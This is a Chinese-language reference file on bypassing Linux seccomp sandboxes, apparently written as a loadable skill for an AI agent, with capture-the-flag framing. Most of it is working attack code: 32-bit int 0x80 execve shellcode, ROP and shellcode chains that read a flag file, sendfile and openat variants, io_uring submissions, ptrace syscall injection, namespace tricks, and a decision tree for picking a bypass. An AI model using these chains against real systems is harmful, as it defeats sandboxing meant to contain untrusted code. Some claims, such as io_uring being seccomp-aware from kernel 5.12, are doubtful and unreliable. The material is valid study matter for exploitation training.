# Seccomp 绕过——架构混淆、io_uring 与允许的 Syscall 链

> **AI 加载指令**：加载本文件以获取 seccomp 过滤器绕过技术。涵盖架构混淆（x86_64/x86 syscall 编号不匹配）、io_uring 绕过、基于 ptrace 的绕过、用于 ORW 的允许 syscall 链、namespace 逃逸以及返回值操纵。假定已加载 [SKILL.md](./SKILL.md) 以识别沙箱类型。

---

## 1. SECCOMP 基础

### Seccomp 模式

| 模式 | 设置方式 | 行为 |
|---|---|---|
| Strict mode | `prctl(PR_SET_SECCOMP, SECCOMP_MODE_STRICT)` | 仅允许 `read`、`write`、`exit`、`sigreturn` |
| Filter mode (BPF) | `prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, prog)` | 由自定义 BPF 程序逐 syscall 决定 |

### BPF 过滤器结构

```c
struct seccomp_data {
    int nr;           // syscall number
    __u32 arch;       // AUDIT_ARCH_X86_64, AUDIT_ARCH_I386, etc.
    __u64 instruction_pointer;
    __u64 args[6];    // syscall arguments
};
```

### 读取 seccomp 规则

```bash
# Dump seccomp filter from binary
seccomp-tools dump ./binary

# Output example:
# line  CODE  JT JF K
# 0000: 0x20 00 00 00000004   A = arch
# 0001: 0x15 00 05 c000003e   if (A != ARCH_X86_64) goto 0007
# 0002: 0x20 00 00 00000000   A = sys_number
# 0003: 0x15 03 00 0000003b   if (A == execve) goto 0007  (KILL)
# 0004: 0x15 02 00 00000142   if (A == execveat) goto 0007 (KILL)
# 0005: 0x06 00 00 7fff0000   return ALLOW
```

---

## 2. 架构混淆

**x86_64 进程可以使用 `int 0x80` 调用 x86（32 位）syscall。** 不同架构的 syscall 编号不同。

### 攻击场景

```
seccomp filter:
  if arch != AUDIT_ARCH_X86_64 → KILL  (blocks 32-bit)
  if nr == 59 (execve) → KILL
  else → ALLOW

Bypass: The filter checks arch correctly. NOT vulnerable to simple confusion.

Vulnerable filter:
  if nr == 59 (execve) → KILL      ← only checks x86_64 syscall numbers
  else → ALLOW
  (no arch check!)

Bypass:
  Use int 0x80 with 32-bit syscall number for execve (11, not 59)
  Filter sees nr=11, doesn't match 59 → ALLOW → execve executes!
```

### x86 与 x86_64 syscall 编号表（关键差异）

| Syscall | x86_64 编号 | x86（32 位）编号 |
|---|---|---|
| read | 0 | 3 |
| write | 1 | 4 |
| open | 2 | 5 |
| execve | 59 | 11 |
| mmap | 9 | 90（旧）/ 192（mmap2） |
| mprotect | 10 | 125 |

### 利用代码

```nasm
; 32-bit execve via int 0x80 from 64-bit process
; Note: registers are truncated to 32 bits
mov ebx, binsh_addr_low32    ; arg1: filename (must be in low 4GB)
xor ecx, ecx                 ; arg2: argv = NULL
xor edx, edx                 ; arg3: envp = NULL
mov eax, 11                  ; __NR_execve (32-bit)
int 0x80                     ; invoke 32-bit syscall interface
```

**约束**：所有地址必须位于低 4GB（32 位可寻址）内。使用 `mmap(addr, size, ..., MAP_32BIT, ...)`，或确保数据位于栈上（在某些配置下栈可能低于 4GB）。

---

## 3. ORW（OPEN-READ-WRITE）链

当 `execve` 被阻止但允许 `open`/`read`/`write` 时：

### 基于 ROP 的 ORW

```python
# Build ROP chain for: open("flag") → read(fd, buf, size) → write(1, buf, size)
rop = b''
# open("flag", O_RDONLY)
rop += p64(pop_rdi) + p64(flag_str_addr)
rop += p64(pop_rsi) + p64(0)           # O_RDONLY
rop += p64(pop_rax) + p64(2)           # SYS_open
rop += p64(syscall_ret)
# read(3, buf, 0x100) — fd=3 (first opened file)
rop += p64(pop_rdi) + p64(3)
rop += p64(pop_rsi) + p64(buf_addr)
rop += p64(pop_rdx) + p64(0x100)
rop += p64(pop_rax) + p64(0)           # SYS_read
rop += p64(syscall_ret)
# write(1, buf, 0x100)
rop += p64(pop_rdi) + p64(1)           # stdout
rop += p64(pop_rsi) + p64(buf_addr)
rop += p64(pop_rdx) + p64(0x100)
rop += p64(pop_rax) + p64(1)           # SYS_write
rop += p64(syscall_ret)
```

### 基于 Shellcode 的 ORW

```nasm
; open
lea rdi, [rip + flag_path]
xor rsi, rsi
mov rax, 2
syscall
; read
mov rdi, rax          ; fd from open
lea rsi, [rsp - 0x100]
mov rdx, 0x100
xor rax, rax
syscall
; write
mov rdi, 1
mov rdx, rax          ; bytes read
lea rsi, [rsp - 0x100]
mov rax, 1
syscall
flag_path: .ascii "flag\x00"
```

### 当 open 被阻止但允许 openat 时

```python
# SYS_openat(AT_FDCWD, "flag", O_RDONLY)
# AT_FDCWD = -100 (0xffffffffffffff9c)
rop += p64(pop_rdi) + p64(0xffffffffffffff9c)  # AT_FDCWD
rop += p64(pop_rsi) + p64(flag_str_addr)
rop += p64(pop_rdx) + p64(0)
rop += p64(pop_rax) + p64(257)                  # SYS_openat
rop += p64(syscall_ret)
```

---

## 4. io_uring 绕过

`io_uring` 是 Linux 的异步 I/O 接口（内核 ≥ 5.1）。io_uring 操作由**内核工作线程**处理，这些线程可能绕过施加在调用线程上的 seccomp 过滤器。

### 原理

- seccomp 过滤器是按线程生效的
- io_uring 提交会创建由 kworker 处理的内核工作项
- kworker 线程可能不会继承 seccomp 过滤器（取决于内核版本）
- 内核 ≥ 5.12 中已修补（`IORING_SETUP_R_DISABLED` 与 seccomp 传播）

### 攻击方式

```c
// Setup io_uring ring
struct io_uring ring;
io_uring_queue_init(8, &ring, 0);

// Submit IORING_OP_OPENAT + IORING_OP_READ + IORING_OP_WRITE
// These operations execute in kernel context, bypassing user seccomp

struct io_uring_sqe *sqe = io_uring_get_sqe(&ring);
io_uring_prep_openat(sqe, AT_FDCWD, "/flag", O_RDONLY, 0);
sqe->user_data = 1;
io_uring_submit(&ring);
// ... read completion, submit read, write operations ...
```

**状态**：已在现代内核中修复。io_uring 操作现在会遵守提交线程的 seccomp。

---

## 5. 基于 PTRACE 的绕过

如果 seccomp 允许 `ptrace` syscall：

```c
// Fork child process (if fork allowed)
pid_t pid = fork();
if (pid == 0) {
    // Child: wait for parent to attach
    raise(SIGSTOP);
    execve("/bin/sh", NULL, NULL);  // will be intercepted by parent
} else {
    // Parent: attach to child
    ptrace(PTRACE_ATTACH, pid, NULL, NULL);
    waitpid(pid, NULL, 0);
    ptrace(PTRACE_CONT, pid, NULL, NULL);
    // Child's execve may succeed if child doesn't have seccomp
    // Or: inject syscalls into child via PTRACE_POKETEXT
}
```

### 通过 ptrace 注入

```c
// Write syscall instruction into child's memory
ptrace(PTRACE_POKETEXT, pid, addr, syscall_bytes);
// Set child's registers
struct user_regs_struct regs;
ptrace(PTRACE_GETREGS, pid, NULL, &regs);
regs.rax = 59;  // execve
regs.rdi = binsh_addr;
regs.rsi = 0;
regs.rdx = 0;
regs.rip = addr;
ptrace(PTRACE_SETREGS, pid, NULL, &regs);
ptrace(PTRACE_CONT, pid, NULL, NULL);
```

---

## 6. 允许的 SYSCALL 链式利用

利用看似无害的被允许 syscall 构建有用的原语：

| 允许的 Syscall | 原语 |
|---|---|
| `mmap` + `mprotect` | 分配 RWX 页 → 写入 shellcode → 跳转 |
| 仅 `mprotect` | 使现有页可执行 |
| `sendfile` | `sendfile(stdout_fd, file_fd, NULL, size)` → 无需 read() 即可外带文件 |
| `splice` + `tee` | 无需 read/write 在 fd 之间移动数据 |
| `process_vm_readv` | 读取另一进程的内存 |
| `prctl(PR_SET_NAME)` | 向内核可见的 comm 字段写入 16 字节 |
| `memfd_create` + `execveat` | 创建匿名文件 → 执行它（若两者均被允许） |

### sendfile ORW 替代方案

```python
# If read/write blocked but sendfile allowed:
# open flag file
rop += pop_rdi + flag_str + pop_rsi + p64(0) + pop_rax + p64(2) + syscall_ret
# sendfile(1, 3, NULL, 0x100)  — out_fd=stdout, in_fd=3
rop += pop_rdi + p64(1) + pop_rsi + p64(3) + pop_rdx + p64(0)
rop += pop_r10 + p64(0x100) + pop_rax + p64(40) + syscall_ret  # SYS_sendfile=40
```

---

## 7. NAMESPACE 与 SECCOMP 的交互

### 使用 unshare 访问文件系统

如果允许 `unshare`：

```c
// Create new mount namespace
unshare(CLONE_NEWNS);
// Mount procfs or other filesystems
mount("proc", "/proc", "proc", 0, NULL);
// Access files via /proc that weren't available before
```

### User Namespace 技巧

```c
// Create user namespace (unprivileged)
unshare(CLONE_NEWUSER);
// Inside: UID 0 (fake root)
// Can mount FUSE, access /proc differently
// Some seccomp filters don't account for namespace changes
```

---

## 8. 返回值操纵

### SECCOMP_RET_ERRNO

某些过滤器返回 `SECCOMP_RET_ERRNO` 而不是 `SECCOMP_RET_KILL`。syscall 会失败，但进程继续运行。

```c
// If filter returns ERRNO for dangerous calls:
// Process survives → try alternative syscalls
// Example: execve returns EPERM → try execveat instead
// Or: brute-force which syscalls are allowed vs killed vs ERRNO
```

### SECCOMP_RET_TRACE

如果过滤器使用 `SECCOMP_RET_TRACE`，追踪器（ptrace 父进程）可以在执行前修改 syscall 编号和参数。

---

## 9. 决策树

```
seccomp filter active
├── Dump rules: seccomp-tools dump ./binary
├── Architecture check present?
│   ├── NO → architecture confusion (use int 0x80 for 32-bit syscalls)
│   └── YES → 32-bit bypass blocked
├── What's blocked?
│   ├── Only execve/execveat → ORW chain (open+read+write or openat+read+write)
│   ├── execve + open → openat? sendfile? io_uring?
│   ├── execve + open + openat → io_uring (if kernel < 5.12)?
│   └── Whitelist mode (only specific allowed)?
│       ├── mmap + mprotect allowed? → shellcode execution
│       ├── sendfile allowed? → file exfiltration without read/write
│       ├── ptrace allowed? → inject syscalls into child
│       └── Check every alternative: splice, tee, process_vm_readv
├── Kernel version?
│   ├── < 5.1 → no io_uring available
│   ├── 5.1–5.11 → io_uring bypass possible
│   └── ≥ 5.12 → io_uring seccomp-aware
├── Can fork/clone?
│   ├── YES + ptrace allowed → inject syscalls into child process
│   └── NO → single-process escape only
└── RET_KILL vs RET_ERRNO?
    ├── RET_KILL → process dies on violation (must avoid blocked calls)
    └── RET_ERRNO → process survives, try alternative syscalls
```
